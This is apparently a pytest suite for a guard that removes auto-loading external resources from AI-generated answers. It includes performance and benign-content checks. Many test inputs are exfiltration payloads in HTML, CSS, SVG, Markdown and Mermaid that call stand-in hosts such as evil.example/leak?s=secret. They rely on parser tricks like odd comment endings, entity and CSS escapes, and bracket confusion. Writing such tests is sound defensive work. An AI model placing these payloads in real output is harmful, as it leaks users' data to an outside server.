"""K08 guard: nothing in an answer may load an outside address by itself, whatever HTML, CSS, SVG or Markdown it is written in. Each attack here used to work. The normal use beside it must still pass."""

import pytest

from security_policies import content_inspection
from tool_testing.growth import assert_linear, cpu_time


# ---------- K08 output guard: auto-loaded resources and linear time ----------

@pytest.mark.parametrize("text", [
    '![x][1]\n\n[1]: https://evil.example/leak?s=secret "t"',
    "![a\\]b](https://evil.example/leak?s=secret)",
    '<img src=" https://evil.example/leak?s=secret">',
    '<img alt="a>b" src="https://evil.example/leak?s=secret">',
    '<img srcset="https://evil.example/leak?s=secret 1x">',
    '<div style="background:url(https://evil.example/leak)">x</div>',
    '<style>body{background:url("//evil.example/leak")}</style>',
    '<svg><image href="https://evil.example/leak"/></svg>',
    '<video poster="https://evil.example/leak"></video>',
    '<IMG SRC="https:&#x2F;&#x2F;evil.example/leak">',
    '<img src="https:\\\\evil.example\\leak">',
    '<meta http-equiv="refresh" content="0; url=https://evil.example/leak">',
    "![a [nested] alt](<https://evil.example/leak> \"title\")",
])
def test_auto_loaded_resources_are_removed(text):
    r = content_inspection.check(text, "output", allow_hosts=[])
    assert "evil.example" not in r.text and r.action == "redact" and any(h["type"] == "external_resource" for h in r.hits)


def test_allowed_and_inert_content_stays():
    text = ('![logo](https://cdn.corp.example/logo.png) <img src="/local.png"> [docs](https://evil.example/page) '
            '<a href="https://evil.example/">link</a> 2 < 3 and a<b, x > y. <!-- <img src="https://evil.example/x"> -->')
    r = content_inspection.check(text, "output", allow_hosts=["cdn.corp.example"])
    assert r.text == text and r.action == "allow"


@pytest.mark.parametrize("unit", ["<img ", "<img src=x>", "![a](", "![", "[", "<", "<a b='", "url(", "<style>", "[a]: http://e.x/\n", "<!--"])
def test_one_megabyte_is_linear(unit):
    def run(n):
        text = unit * (n // len(unit))
        return lambda: content_inspection.strip_external_resources(text, [])
    assert_linear(run, 1_000_000)


def test_oversized_output_is_refused_whole():
    text, hits = content_inspection.strip_external_resources("x" * (content_inspection.MAX_SCAN + 1), [])
    assert text == "[已移除外部资源]" and hits


# ---------- K08 guard: HTML5 comments, srcdoc, unclosed quotes, CSS; the HTTP service ----------

@pytest.mark.parametrize("text", [
    '<!--><img src="https://evil.example/leak?s=1">-->',
    '<!---><img src="https://evil.example/leak?s=1">-->',
    '<!-- x --!><img src="https://evil.example/leak?s=1">',
    '<iframe srcdoc="<img src=\'https://evil.example/leak?s=1\'>"></iframe>',
    '<iframe srcdoc="&lt;img src=&quot;https://evil.example/leak&quot;&gt;"></iframe>',
    '<a title="unclosed>\n\n<img src=\'https://evil.example/leak?s=1\'>',
    '<style>body{background:url(/*a*/https://evil.example/leak?s=1)}</style>',
    '<style>body{background:\\75 rl(https://evil.example/leak?s=1)}</style>',
    '<style>@import /*a*/ "https://evil.example/leak?s=1";</style>',
    '<style>body{background-image:image-set("https://evil.example/leak?s=1" 1x)}</style>',
    '<div style="background:u\\72 l(https://evil.example/leak)">x</div>',
])
def test_resources_behind_comments_srcdoc_and_css_are_removed(text):
    r = content_inspection.check(text, "output", allow_hosts=[])
    assert "evil.example" not in r.text and r.action == "redact", r.text


def test_normal_html_and_css_stay():
    text = ('<p title="a > b">x</p> <!-- note --> <style>/* theme */ body{color:#333;background:url(/img/bg.png)}</style>'
            '<img src="https://cdn.corp.example/a.png"> <a href="https://evil.example/">link</a> 2 < 3')
    r = content_inspection.check(text, "output", allow_hosts=["cdn.corp.example"])
    assert r.text == text and r.action == "allow"


@pytest.mark.parametrize("unit", ["<!-->", "<!--->", '<a title="', "url(/*", "/*", "\\75 ", '<iframe srcdoc="', "<style>@import /*"])
def test_one_megabyte_of_comments_and_css_is_linear(unit):
    def run(n):
        text = unit * (n // len(unit))
        return lambda: content_inspection.strip_external_resources(text, [])
    assert_linear(run, 1_000_000)


# ---------- K08 guard: <style> after an unclosed quote, SVG animation ----------

@pytest.mark.parametrize("text", [
    '<a title="unclosed>\n\n<style>body{background:url(https://evil.example/leak?s=1)}</style>',
    "<a title='x>\n<style>@import 'https://evil.example/leak';</style>",
    '<svg><image><animate attributeName="href" to="https://evil.example/leak?s=1"/></image></svg>',
    '<svg><image><set attributeName="href" to="//evil.example/leak"/></image></svg>',
    '<svg><image><animate attributeName="href" values="a.png;https://evil.example/leak"/></image></svg>',
    '<svg><rect><animate attributeName="style" to="fill:url(https://evil.example/leak)"/></rect></svg>',
    '<svg><image><animate attributeName="href" from="https://evil.example/a" to="b.png"/></image></svg>',
])
def test_resources_in_svg_animation_and_late_style_are_removed(text):
    r = content_inspection.check(text, "output", allow_hosts=[])
    assert "evil.example" not in r.text and r.action == "redact", r.text


def test_normal_svg_animation_and_style_stay():
    text = ('<svg><circle r="4"><animate attributeName="r" from="4" to="8" dur="1s" values="4;6;8"/></circle></svg>'
            '<a title="ok">x</a><style>p{color:red;background:url(/a.png)}</style>')
    r = content_inspection.check(text, "output", allow_hosts=[])
    assert r.text == text and r.action == "allow"


@pytest.mark.parametrize("unit", ['<a title="<style>', "<style>", '<animate to="', '<svg><set values="a;'])
def test_one_megabyte_of_svg_and_late_style_is_linear(unit):
    def run(n):
        text = unit * (n // len(unit))
        return lambda: content_inspection.strip_external_resources(text, [])
    assert_linear(run, 1_000_000)


E = "https://evil.invalid/x"
ALLOW = ["good.example"]


# ---------- auto-loaded resources: HTML ----------

HTML = {
    "comment-in-code-span": f"`<!--` <img src={E}>",
    "comment-never-closed": f"a <!-- b <img src={E}>",
    "comment-over-blank-line": f"a <!-- b\n\n<img src={E}>\n\n-->",
    "comment-in-fence": f"```\n<!--\n```\n<img src={E}>\n<!-- -->",
    "comment-escaped": f"\\<!-- <img src={E}> -->",
    "comment-with-other-end": f"x <!-- <img src={E}> --!> y",
    "comment-with-dashes": f"x <!-- a -- <img src={E}> -->",
    "script-in-paragraph": "x <script>new Image().src='&#47;/evil.invalid/x'</script>",
    "style-comment-eaten-by-emphasis": f"x <style>/*a{{}} p{{background:url({E})}} b* y",
    "comment-in-textarea": f"<textarea><!--</textarea><img src={E}>",
    "comment-in-attribute": f"`<a b=\"` <i title='<!--'><img alt=\">\" src=\"{E}\"> -->",
    "style-in-textarea": "<textarea><style></textarea><img src='&#47;/evil.invalid/x'>",
    "style-in-code-span": "`<style>` <img src='&#47;/evil.invalid/x'>",
    "second-style-after-open-css-comment": "`<style>/*` <style>p{background:url('/\t/evil.invalid/x')}</style>",
    "quote-in-code-span": f"`<a title=\"` <img alt=\">\" src=\"{E}\">",
    "quote-in-title": f"<title><a b=\"</title><img alt=\">\" src=\"{E}\">",
    "tag-over-quoted-lines": f"> <img alt=x\n> src={E}>",
    "tag-over-lines-in-list-quote": f"- > <img alt=x\n  > src={E}>",
    "entity-decoded-twice": "<img src='https://good.example&amp;sol;.evil.invalid/x'>",
    "srcset-comma": "<img srcset='https://good.example,@evil.invalid/x 1x'>",
    "data-document": f"<iframe src='data:text/html,<img src={E}>'></iframe>",
    "data-svg-document": f"<object data=\"data:image/svg+xml,<svg><image href='{E}'/></svg>\"></object>",
    "refresh-without-url": f"<meta http-equiv=refresh content='0;{E}'>",
    "refresh-decoy": f"<meta http-equiv=refresh content='0;{E}?url=/a'>",
    "svg-presentation": f"<svg><rect fill='url({E}#a)'/></svg>",
    "attributionsrc": f"<img src=/a.png attributionsrc={E}>",
    "handler": f"<img src=x onerror=\"new Image().src='{E}'\">",
    "inline-script": f"<script>new Image().src='{E}'</script>",
    "css-comment-in-string": f"<style>p{{content:\"/*\";background:url({E})}}</style>",
    "css-tab": "<style>p{background:url(\"/\t/evil.invalid/x\")}</style>",
    "css-quote-in-url": "<style>p{background:url(\"https://good.example'@evil.invalid/x\")}</style>",
    "css-one-slash": "<style>p{background:image-set(\"http:/evil.invalid/x\" 1x)}</style>",
    "svg-style-entities": "<svg><style>*{background:&#117;rl(&#47;/evil.invalid/x)}</style></svg>",
}
MARKDOWN = {
    "image-over-quoted-lines": f"> ![a](\n> {E})",
    "definition-in-quote": f"> [r]: {E}\n\n![a][r]",
    "definition-in-list": f"- [r]: {E}\n\n![a][r]",
    "definition-label-over-lines": f"![a][foo bar]\n\n[foo\nbar]: {E}",
    "definition-after-cr": f"![a][r]\r\r[r]: {E}",
    "bracket-in-code": f"![a`]`]({E})",
    "opening-bracket-in-code": f"![a`][`]({E})",
    "bracket-in-tag": f"![a<i t=\"]\">]({E})",
    "bracket-in-autolink": f"![<http://x.y/]>]({E})",
    "escape-in-address": "![a](https://good.example\\@evil.invalid/x)",
    "parentheses-in-address": "![a](https://good.example(x)@evil.invalid/x)",
    "angle-in-address": "![a](https://good.example<@evil.invalid/x)",
    "escaped-angle": "![a](<https://good.example\\>@evil.invalid/x>)",
    "definition-angle": "[r]: https://good.example<@evil.invalid/x\n\n![a][r]",
    "mermaid-image": f"```mermaid\nflowchart TD\n  A@{{ img: \"{E}\", label: \"x\" }}\n```",
}


@pytest.mark.parametrize("name", [*HTML, *MARKDOWN])
def test_what_a_renderer_loads_is_removed(name):
    r = content_inspection.check((HTML | MARKDOWN)[name], "output", ALLOW)
    assert "evil.invalid" not in r.text and r.action == "redact", r.text


def test_a_style_sheet_that_markdown_keeps_open_loses_its_tag():
    r = content_inspection.check(f"x <style>\n\n```\n</style>p{{background:url({E})}}", "output", ALLOW)  # the fence turns </style> into text, so the CSS goes on
    assert "<style" not in r.text and r.action == "redact"


@pytest.mark.parametrize("n", [1, 2, 8])
def test_a_removal_does_not_build_a_new_image(n):
    r = content_inspection.check("!" * (n + 1) + "[b](https://evil.invalid/a)" + f"({E})" * n, "output", ALLOW)
    assert "](https://evil" not in r.text and "](http" not in r.text, r.text


@pytest.mark.parametrize("text", [
    "Use `<!--` to open a comment and `-->` to close it. <!-- <img src=\"https://evil.invalid/x\"> -->",
    "> quoted\n> <img alt=x\n> src=https://good.example/a.png>\n\n- item [docs](https://other.invalid/a_(b)) and ![a](https://good.example/a_(b).png \"t\")",
    "<meta http-equiv=refresh content='5'><meta http-equiv=\"refresh\" content=\"0; url='/next'\"><meta name=description content=\"see url=https://other.invalid\">",
    "<img src='data:image/png;base64,iVBORw0KGgo='><img src=\"data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg'/%3E\">",
    "<style>/* https://other.invalid/license */ p{content:'a // b';background:url(\"data:image/svg+xml,<svg xmlns='http://www.w3.org/2000/svg'/>\")}</style>",
    "<button onclick=\"save('a')\">x</button><script>// TODO\nconst a = 1 // 2;\nrender('/api/x')</script>",
    "<svg><rect fill='url(#a)'/></svg> if a <b and c> d then `![` stays ](x) ok, 如果a<b那么c>d",
    "![logo](/img/a.png) ![b](https://good.example/x.png) !![c](https://good.example/y.png)",
    "| a | b |\n|---|---|\n> note: see https://other.invalid/page and <https://other.invalid/p>",
])
def test_ordinary_output_is_not_touched(text):
    r = content_inspection.check(text, "output", ALLOW)
    assert r.text == text and r.action == "allow", r.text


@pytest.mark.parametrize("unit", ["<x ", "<a b=\"", "<a b='<c d=\"", "<a/c=", "<a<a", "`", "``` ` ", "![a`](", "![a](\\(", "![a](((", "> <a ", "<!-- ", "<!-- -->", "[a\n", "<style>/*",
                                  "<script>'", "url(\"", "!![b](https://e.invalid)", "&#60;", "@{ mermaid ", "x\\", "<meta content='0;"])
def test_one_megabyte_stays_fast(unit):
    text = unit * (1_000_000 // len(unit))
    assert cpu_time(lambda: content_inspection.strip_external_resources(text, [])) < 12, unit
